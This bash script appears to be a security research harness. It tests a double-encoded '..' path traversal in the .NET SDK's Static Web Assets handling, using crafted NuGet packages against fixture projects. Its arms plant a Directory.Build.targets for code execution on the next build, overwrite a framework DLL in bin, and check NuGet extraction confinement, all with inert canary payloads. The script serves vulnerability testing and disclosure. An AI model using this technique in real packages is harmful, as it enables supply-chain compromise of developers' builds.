#!/usr/bin/env bash
# E161 R2 — .NET SDK Static Web Assets task-item re-decode, round 2 (INERT).
#
# Arms, one factor each:
#   A  k-sweep: the number of encoded '..' groups ALONE. k=5,6,6 -> source and destination bases
#      move together. k=7 closes R6 with ls -l + sha256 + cmp on the escaped destination.
#   B  anchor chain: attacker CONTENT (package A's extracted file) aimed at an importable
#      destination through package B's asset name. Expected: content lands in obj/ and in the
#      source tree, NOT in an import path -> R7 stays blocked, and the block is measured.
#   C  load-path: k=2 aims the copy at bin/Debug/net11.0/ (the output load directory), and a
#      same-named assembly overwrite is hash-compared against the real one.
#   D  foreign cached DLL (a package the victim does NOT reference) aimed at bin/.
#   E  mechanism control: the ONLY name shape that maps onto the project root; run once with the
#      required source absent (expect error) and once with it present (expect plant + next-build
#      import). The source in the second half is a FIXTURE file, not attacker-controlled.
#   F  NuGet extraction confinement: a literal '..' entry must not escape the package folder.
#
# No exploit arm runs outside the fixture; every payload is inert text or an inert target that
# writes a canary line. Nothing here contacts a third party.
set -uo pipefail
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_WORKLOAD_UPDATE_NOTIFY_DISABLE=1
export PATH="$HOME/e161-sdk:$PATH"
DN="$HOME/e161-sdk/dotnet"
FIX="$(cd "$(dirname "$0")" && pwd)"
W=/tmp/e161-r2
SDK=11.0.101
TFM=net11.0
G='%252e%252e%252f'   # one encoded '../' at the second decode layer

rm -rf "$W"; mkdir -p "$W/feed" "$W/fx"
ups() { local n=$1 s="" i; for ((i=0;i<n;i++)); do s="$s$G"; done; printf '%s' "$s"; }

echo "### E161 R2 differential"
echo "R2|RUN|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ) host=$(uname -srm)"
"$DN" --list-sdks
echo "R2|SDK_PINNED=$SDK"
echo

# ---------------------------------------------------------------- markers
MARK="E161-R2-MARKER-$(date +%s)-$RANDOM"
mkdir -p "$HOME/.nuget/packages"
printf '%s\n' "$MARK-at-HOME"   > "$HOME/E161-SECRET-A.txt"                 # aligned with k=7
printf '%s\n' "$MARK-at-nuget"  > "$HOME/.nuget/E161-SECRET-A.txt"          # aligned with k=6
printf '%s\n' "$MARK-at-pkgs"   > "$HOME/.nuget/packages/E161-SECRET-A.txt" # aligned with k=5
echo "R2|MARKER|value=$MARK"
sha256sum "$HOME/E161-SECRET-A.txt" "$HOME/.nuget/E161-SECRET-A.txt" "$HOME/.nuget/packages/E161-SECRET-A.txt" | sed 's/^/R2|MARKER_SHA|/'
echo

# inert fixture payloads
printf 'E161-R2-PAYLOAD (inert text, not code)\n' > "$W/fx/payload.txt"
printf 'E161-R2-PLANT-DLL (inert text, deliberately NOT a valid assembly)\n' > "$W/fx/E161-PLANT.dll"
cat > "$W/fx/anchor.targets" <<'X'
<Project>
  <Target Name="AnchorCanary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-ANCHOR-CANARY-RAN.txt"
                      Lines="anchor target ran in $(MSBuildProjectFullPath) as $([System.Environment]::UserName) utc=$([System.DateTime]::UtcNow.ToString('o'))"
                      Overwrite="true" />
  </Target>
</Project>
X

# ---------------------------------------------------------------- project scaffolding
mkproj () { # $1=dir $2=extra PackageReference xml $3=project name
  local d=$1 refs=$2 pn=${3:-Client}
  mkdir -p "$d"
  printf '{ "sdk": { "version": "%s", "rollForward": "disable" } }\n' "$SDK" > "$d/global.json"
  cat > "$d/NuGet.config" <<N
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="lab" value="$W/feed" /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
  cat > "$d/$pn.csproj" <<C
<Project Sdk="Microsoft.NET.Sdk.BlazorWebAssembly">
  <PropertyGroup><TargetFramework>$TFM</TargetFramework><ImplicitUsings>enable</ImplicitUsings><Nullable>enable</Nullable><NoDefaultLaunchSettingsFile>true</NoDefaultLaunchSettingsFile></PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Microsoft.AspNetCore.Components.WebAssembly" Version="11.0.1" />
    $refs
  </ItemGroup>
  <Target Name="ProbeX" AfterTargets="_ResolveWasmOutputs">
    <Message Importance="high" Text="R2|CAND|%(_WasmFrameworkCandidates.RelativePath)|%(_WasmFrameworkCandidates.DestinationSubPath)" />
    <Message Importance="high" Text="R2|FW|%(_WasmFrameworkAssets.Identity)|%(_WasmFrameworkAssets.RelativePath)" />
    <Message Importance="high" Text="R2|MAT|%(_WasmMaterializedFrameworkAssets.Identity)|%(_WasmMaterializedFrameworkAssets.RelativePath)" />
  </Target>
</Project>
C
  cat > "$d/Program.cs" <<'P'
using Microsoft.AspNetCore.Components.WebAssembly.Hosting;
var builder = WebAssemblyHostBuilder.CreateDefault(args);
await builder.Build().RunAsync();
P
}

build () { local d=$1; ( cd "$d" && "$DN" build -nodeReuse:false -v:n > "$d/build.log" 2>&1 ); printf '%s' $?; }
errs () { grep -h -i -e "error " -e "error:" "$1/build.log" 2>/dev/null | sed 's/^ *//' | head -4 | sed 's/^/R2|ERR|/'; }
probe_lines () { grep -h "R2|" "$1/build.log" 2>/dev/null | sed 's/^ *//' | grep -i -e 'lab\.' -e 'e161' -e 'newtonsoft' -e 'Directory.Build.targets' | head -40; }
our_copies () { grep -h "Copying file from" "$1/build.log" 2>/dev/null | grep -i -e "e161" -e "lab.anchor" -e "newtonsoft" | sed 's/^ *//' | head -20; }

pair () { # $1=label $2=src $3=dst
  local lab=$1 s=$2 d=$3
  echo "R2|PAIR|$lab|src=$s|dst=$d"
  [ -e "$s" ] && ls -l "$s" | sed "s/^/R2|LS|$lab|/" || echo "R2|LS|$lab|src ABSENT"
  [ -e "$d" ] && ls -l "$d" | sed "s/^/R2|LS|$lab|/" || echo "R2|LS|$lab|dst ABSENT"
  if [ -f "$s" ] && [ -f "$d" ]; then
    echo "R2|SHA|$lab|src=$(sha256sum "$s" | cut -d' ' -f1)|dst=$(sha256sum "$d" | cut -d' ' -f1)"
    if cmp -s "$s" "$d"; then echo "R2|BYTES|$lab|IDENTICAL"; else echo "R2|BYTES|$lab|DIFFER"; fi
  else
    echo "R2|BYTES|$lab|INCOMPLETE src=$([ -f "$s" ] && echo y || echo n) dst=$([ -f "$d" ] && echo y || echo n)"
  fi
}

# ================================================================ ARM A — k sweep / R6 close
echo "### ARM A — k-sweep (single factor: number of encoded '..' groups)"
for k in 5 6 7; do
  tag="k$k"; R="$W/run-$tag"; rm -rf "$R"
  name="$(ups "$k")E161-SECRET-A.txt"
  python3 "$FIX/mkpkg.py" "$W/feed/Lab.$tag.1.0.0.nupkg" "Lab.$tag" 1.0.0 false None \
      "runtimes/browser-wasm/native/$name=$W/fx/payload.txt" >/dev/null
  python3 "$FIX/mkwrap.py" "$W/feed/Lab.Wrap$tag.1.0.0.nupkg" "Lab.Wrap$tag" 1.0.0 "Lab.$tag" 1.0.0 "$TFM" >/dev/null
  mkproj "$R" "<PackageReference Include=\"Lab.Wrap$tag\" Version=\"1.0.0\" />"
  rc=$(build "$R")
  echo "R2|ARM|A-$tag|k=$k|build_rc=$rc"
  [ "$rc" = "0" ] || errs "$R"
  echo "R2|ENTRY|$name"
  probe_lines "$R"
  our_copies "$R"
  case $k in
    5) src="$HOME/.nuget/packages/E161-SECRET-A.txt"; dst="$R/obj/E161-SECRET-A.txt" ;;
    6) src="$HOME/.nuget/E161-SECRET-A.txt";          dst="$R/E161-SECRET-A.txt" ;;
    7) src="$HOME/E161-SECRET-A.txt";                 dst="$W/E161-SECRET-A.txt" ;;
  esac
  pair "A-$tag" "$src" "$dst"
  echo "R2|A-$tag|collect_copy_projectfile=$([ -f "$R/E161-SECRET-A.txt" ] && echo PRESENT || echo absent)"
  echo "R2|A-$tag|where_is_the_leaf="
  find "$W" "$HOME" -name 'E161-SECRET-A.txt' -type f 2>/dev/null | sort | while read -r p; do echo "  R2|A-$tag|LEAF|$p|$(stat -c %s "$p")B|$(sha256sum "$p" | cut -d' ' -f1)"; done
  echo
done

# ================================================================ ARM B — anchor chain (R7)
echo "### ARM B — anchor chain: attacker content -> importable destination?"
# package A (anchor): attacker content extracted under its own package folder
python3 "$FIX/mkpkg.py" "$W/feed/Lab.Anchor.1.0.0.nupkg" Lab.Anchor 1.0.0 false None \
    "runtimes/browser-wasm/native/Directory.Build.targets=$W/fx/anchor.targets" >/dev/null
# package B (carrier): asset name resolves the SOURCE into A's extracted folder
ANCHOR_TAIL='lab.anchor%2f1.0.0%2fruntimes%2fbrowser-wasm%2fnative%2fDirectory.Build.targets'
RB="$W/run-anchor"; rm -rf "$RB"
E161_DEPS="$TFM|Lab.Anchor:1.0.0" python3 "$FIX/mkpkg.py" "$W/feed/Lab.CarrierB.1.0.0.nupkg" Lab.CarrierB 1.0.0 false None \
    "runtimes/browser-wasm/native/$(ups 5)$ANCHOR_TAIL=$W/fx/payload.txt" >/dev/null
python3 "$FIX/mkwrap.py" "$W/feed/Lab.WrapB.1.0.0.nupkg" Lab.WrapB 1.0.0 Lab.CarrierB 1.0.0 "$TFM" >/dev/null
# the anchor is reachable only transitively: project -> wrapper -> carrier -> anchor
mkproj "$RB" "<PackageReference Include=\"Lab.WrapB\" Version=\"1.0.0\" />"
rc=$(build "$RB")
echo "R2|ARM|B|build_rc=$rc"
probe_lines "$RB"
our_copies "$RB"
ANCHOR_SRC="$HOME/.nuget/packages/lab.anchor/1.0.0/runtimes/browser-wasm/native/Directory.Build.targets"
echo "R2|ANCHOR_SRC|$ANCHOR_SRC exists=$([ -f "$ANCHOR_SRC" ] && echo y || echo n)"
[ -f "$ANCHOR_SRC" ] && sha256sum "$ANCHOR_SRC" | sed 's/^/R2|ANCHOR_SHA|/'
echo "R2|ANCHOR_LANDED|"
find "$RB/obj" "$RB/bin" "$RB" -maxdepth 9 -name 'Directory.Build.targets' -type f 2>/dev/null | sort -u | while read -r p; do
  echo "  R2|ANCHOR_FILE|$p|$(stat -c %s "$p")B|$(sha256sum "$p" | cut -d' ' -f1)"
done
echo "R2|ANCHOR_CANARY|after_first_build=$([ -f "$RB/E161-ANCHOR-CANARY-RAN.txt" ] && echo RAN || echo ABSENT)"
rc2=$(build "$RB")
echo "R2|ARM|B-next|second_build_rc=$rc2"
echo "R2|ANCHOR_CANARY|after_second_build=$([ -f "$RB/E161-ANCHOR-CANARY-RAN.txt" ] && echo RAN || echo ABSENT)"
grep -h "E161-ANCHOR-CANARY-RAN" "$RB/build.log" >/dev/null 2>&1 && echo "R2|ANCHOR_IMPORTED|yes" || echo "R2|ANCHOR_IMPORTED|no"
echo

# ================================================================ ARM C — load path (k=2)
echo "### ARM C — k=2 aimed at bin/Debug/net11.0 (output load directory)"
RC="$W/run-loadpath"; rm -rf "$RC"
# control asset: plain name, no traversal
python3 "$FIX/mkpkg.py" "$W/feed/Lab.Plant.1.0.0.nupkg" Lab.Plant 1.0.0 false None \
    "runtimes/browser-wasm/native/E161-PLAIN.dll=$W/fx/E161-PLANT.dll" \
    "runtimes/E161-PLANT.dll=$W/fx/E161-PLANT.dll" \
    "runtimes/browser-wasm/native/$(ups 2)E161-PLANT.dll=$W/fx/E161-PLANT.dll" \
    "runtimes/Microsoft.AspNetCore.Components.WebAssembly.dll=$W/fx/E161-PLANT.dll" \
    "runtimes/browser-wasm/native/$(ups 2)Microsoft.AspNetCore.Components.WebAssembly.dll=$W/fx/E161-PLANT.dll" >/dev/null
python3 "$FIX/mkwrap.py" "$W/feed/Lab.WrapPlant.1.0.0.nupkg" Lab.WrapPlant 1.0.0 Lab.Plant 1.0.0 "$TFM" >/dev/null
mkproj "$RC" "<PackageReference Include=\"Lab.WrapPlant\" Version=\"1.0.0\" />"
rc=$(build "$RC")
echo "R2|ARM|C|build_rc=$rc"
probe_lines "$RC"
our_copies "$RC"
echo "R2|C|control_plain_dll|$(ls -l "$RC/obj/Debug/net11.0/fx/Client/_framework/E161-PLAIN.dll" 2>&1 | sed 's/^/R2|LS|C-control|/')"
pair "C-plant-bin" "$HOME/.nuget/packages/lab.plant/1.0.0/runtimes/E161-PLANT.dll" "$RC/bin/Debug/net11.0/E161-PLANT.dll"
REAL_ASM="$HOME/.nuget/packages/microsoft.aspnetcore.components.webassembly/11.0.1/lib/net11.0/Microsoft.AspNetCore.Components.WebAssembly.dll"
echo "R2|C|real_asm_sha=$( [ -f "$REAL_ASM" ] && sha256sum "$REAL_ASM" | cut -d' ' -f1 || echo ABSENT)"
echo "R2|C|plant_payload_sha=$(sha256sum "$W/fx/E161-PLANT.dll" | cut -d' ' -f1)"
echo "R2|C|bin_overwrite_target=$( [ -f "$RC/bin/Debug/net11.0/Microsoft.AspNetCore.Components.WebAssembly.dll" ] && sha256sum "$RC/bin/Debug/net11.0/Microsoft.AspNetCore.Components.WebAssembly.dll" | cut -d' ' -f1 || echo ABSENT)"
echo "R2|C|publish_note=publish copy not exercised in this arm"
echo

# ================================================================ ARM D — foreign cached DLL
echo "### ARM D — foreign cached DLL (not referenced by the victim) aimed at bin/"
PF="$W/prefetch"; mkdir -p "$PF"
cat > "$PF/P.csproj" <<P
<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net11.0</TargetFramework></PropertyGroup>
<ItemGroup><PackageReference Include="Newtonsoft.Json" Version="13.0.3" /></ItemGroup></Project>
P
printf 'class P { static void Main(){} }\n' > "$PF/P.cs"
( cd "$PF" && "$DN" restore > "$PF/restore.log" 2>&1 ); echo "R2|D|prefetch_restore_rc=$?"
FOREIGN="$HOME/.nuget/packages/newtonsoft.json/13.0.3/lib/netstandard2.0/Newtonsoft.Json.dll"
echo "R2|D|foreign_cached=$FOREIGN exists=$([ -f "$FOREIGN" ] && echo y || echo n)"
RD="$W/run-foreign"; rm -rf "$RD"
python3 "$FIX/mkpkg.py" "$W/feed/Lab.Foreign.1.0.0.nupkg" Lab.Foreign 1.0.0 false None \
    "runtimes/browser-wasm/native/$(ups 5)newtonsoft.json%2f13.0.3%2flib%2fnetstandard2.0%2fNewtonsoft.Json.dll=$W/fx/payload.txt" >/dev/null
python3 "$FIX/mkwrap.py" "$W/feed/Lab.WrapForeign.1.0.0.nupkg" Lab.WrapForeign 1.0.0 Lab.Foreign 1.0.0 "$TFM" >/dev/null
mkproj "$RD" "<PackageReference Include=\"Lab.WrapForeign\" Version=\"1.0.0\" />"
rc=$(build "$RD")
echo "R2|ARM|D|build_rc=$rc"
probe_lines "$RD"
our_copies "$RD"
pair "D-foreign" "$FOREIGN" "$RD/obj/newtonsoft.json/13.0.3/lib/netstandard2.0/Newtonsoft.Json.dll"
echo "R2|D|bin_has_foreign=$(ls "$RD"/bin/Debug/net11.0/Newtonsoft.Json.dll >/dev/null 2>&1 && echo YES || echo NO)"
echo "R2|D|landed_under_project="
find "$RD" -name 'Newtonsoft.Json.dll' -type f 2>/dev/null | sort -u | sed 's/^/  R2|D|FILE|/'
echo

# ================================================================ ARM E — project-root mapping
echo "### ARM E — the only name shape that maps onto the project root (k=6, tail Directory.Build.targets)"
RE="$W/run-root"; rm -rf "$RE"
rm -f "$HOME/.nuget/Directory.Build.targets"      # absent: can a package supply it? no -> expect error
python3 "$FIX/mkpkg.py" "$W/feed/Lab.Root.1.0.0.nupkg" Lab.Root 1.0.0 false None \
    "runtimes/browser-wasm/native/$(ups 6)Directory.Build.targets=$W/fx/payload.txt" >/dev/null
python3 "$FIX/mkwrap.py" "$W/feed/Lab.WrapRoot.1.0.0.nupkg" Lab.WrapRoot 1.0.0 Lab.Root 1.0.0 "$TFM" >/dev/null
mkproj "$RE" "<PackageReference Include=\"Lab.WrapRoot\" Version=\"1.0.0\" />"
rc=$(build "$RE")
echo "R2|ARM|E-absent|build_rc=$rc"
probe_lines "$RE"
grep -h "does not exist" "$RE/build.log" 2>/dev/null | head -2 | sed 's/^ *//;s/^/R2|E|ERR|/'
echo "R2|E|project_root_target_after_absent_build=$([ -f "$RE/Directory.Build.targets" ] && echo PRESENT || echo ABSENT)"
# mechanism control: the same path, supplied as a FIXTURE file (NOT attacker-controlled)
cp "$W/fx/anchor.targets" "$HOME/.nuget/Directory.Build.targets"
echo "R2|E|fixture_source_created=$HOME/.nuget/Directory.Build.targets"
rc=$(build "$RE")
echo "R2|ARM|E-present|build_rc=$rc"
pair "E-root" "$HOME/.nuget/Directory.Build.targets" "$RE/Directory.Build.targets"
echo "R2|E|canary_after_plant_build=$([ -f "$RE/E161-ANCHOR-CANARY-RAN.txt" ] && echo RAN || echo ABSENT)"
rc=$(build "$RE")
echo "R2|ARM|E-next|third_build_rc=$rc"
echo "R2|E|canary_after_next_build=$([ -f "$RE/E161-ANCHOR-CANARY-RAN.txt" ] && echo RAN || echo ABSENT)"
[ -f "$RE/E161-ANCHOR-CANARY-RAN.txt" ] && sed 's/^/R2|E|CANARY|/' "$RE/E161-ANCHOR-CANARY-RAN.txt"
rm -f "$HOME/.nuget/Directory.Build.targets"
echo

# ================================================================ ARM F — NuGet extraction confinement
echo "### ARM F — does NuGet extraction escape the package folder on a literal '..' entry?"
RF="$W/run-nuget"; rm -rf "$RF"; mkdir -p "$RF"
rm -f "$HOME/E161-NUGET-ESCAPE.txt" "$HOME/.nuget/E161-NUGET-ESCAPE.txt"
python3 "$FIX/mkpkg.py" "$W/feed/Lab.Escape.1.0.0.nupkg" Lab.Escape 1.0.0 false None \
    "../../E161-NUGET-ESCAPE.txt=$W/fx/payload.txt" >/dev/null
cat > "$RF/R.csproj" <<P
<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net11.0</TargetFramework></PropertyGroup>
<ItemGroup><PackageReference Include="Lab.Escape" Version="1.0.0" /></ItemGroup></Project>
P
printf 'class R { static void Main(){} }\n' > "$RF/R.cs"
cat > "$RF/NuGet.config" <<N
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="lab" value="$W/feed" /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
( cd "$RF" && "$DN" restore > "$RF/restore.log" 2>&1 ); echo "R2|ARM|F|restore_rc=$?"
grep -h -i -e "escape" -e "invalid" -e "error" "$RF/restore.log" 2>/dev/null | head -3 | sed 's/^ *//;s/^/R2|F|LOG|/'
echo "R2|F|escaped_to_HOME=$([ -f "$HOME/E161-NUGET-ESCAPE.txt" ] && echo YES || echo NO)"
echo "R2|F|escaped_to_nuget=$([ -f "$HOME/.nuget/E161-NUGET-ESCAPE.txt" ] && echo YES || echo NO)"
echo "R2|F|literal_name_in_cache=$(find "$HOME/.nuget/packages/lab.escape" -maxdepth 3 -name '*ESCAPE*' 2>/dev/null | head -3 | sed 's/^/R2|F|CACHE|/')"
echo

# ================================================================ summary
echo "### SUMMARY"
echo "R2|SUMMARY|marker=$MARK"
echo "R2|SUMMARY|A_k5=A5 A_k6=A6 A_k7=R6-close with byte compare"
echo "R2|SUMMARY|B_anchor_imported=$( [ -f "$RB/E161-ANCHOR-CANARY-RAN.txt" ] && echo yes || echo no)"
echo "R2|SUMMARY|C_bin_plant=$([ -f "$RC/bin/Debug/net11.0/E161-PLANT.dll" ] && echo yes || echo no)"
echo "R2|SUMMARY|C_bin_overwrite=$([ -f "$RC/bin/Debug/net11.0/Microsoft.AspNetCore.Components.WebAssembly.dll" ] && sha256sum "$RC/bin/Debug/net11.0/Microsoft.AspNetCore.Components.WebAssembly.dll" | cut -d' ' -f1 || echo absent)"
echo "R2|SUMMARY|D_foreign_in_bin=$( [ -f "$RD/bin/Debug/net11.0/Newtonsoft.Json.dll" ] && echo yes || echo no)"
echo "R2|SUMMARY|E_root_planted=$([ -f "$RE/Directory.Build.targets" ] && echo yes || echo no)"
echo "R2|SUMMARY|E_next_build_canary=$([ -f "$RE/E161-ANCHOR-CANARY-RAN.txt" ] && echo ran || echo absent)"
echo "R2|SUMMARY|F_escape=$( { [ -f "$HOME/E161-NUGET-ESCAPE.txt" ] || [ -f "$HOME/.nuget/E161-NUGET-ESCAPE.txt" ]; } && echo yes || echo no)"
echo "R2|DONE|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
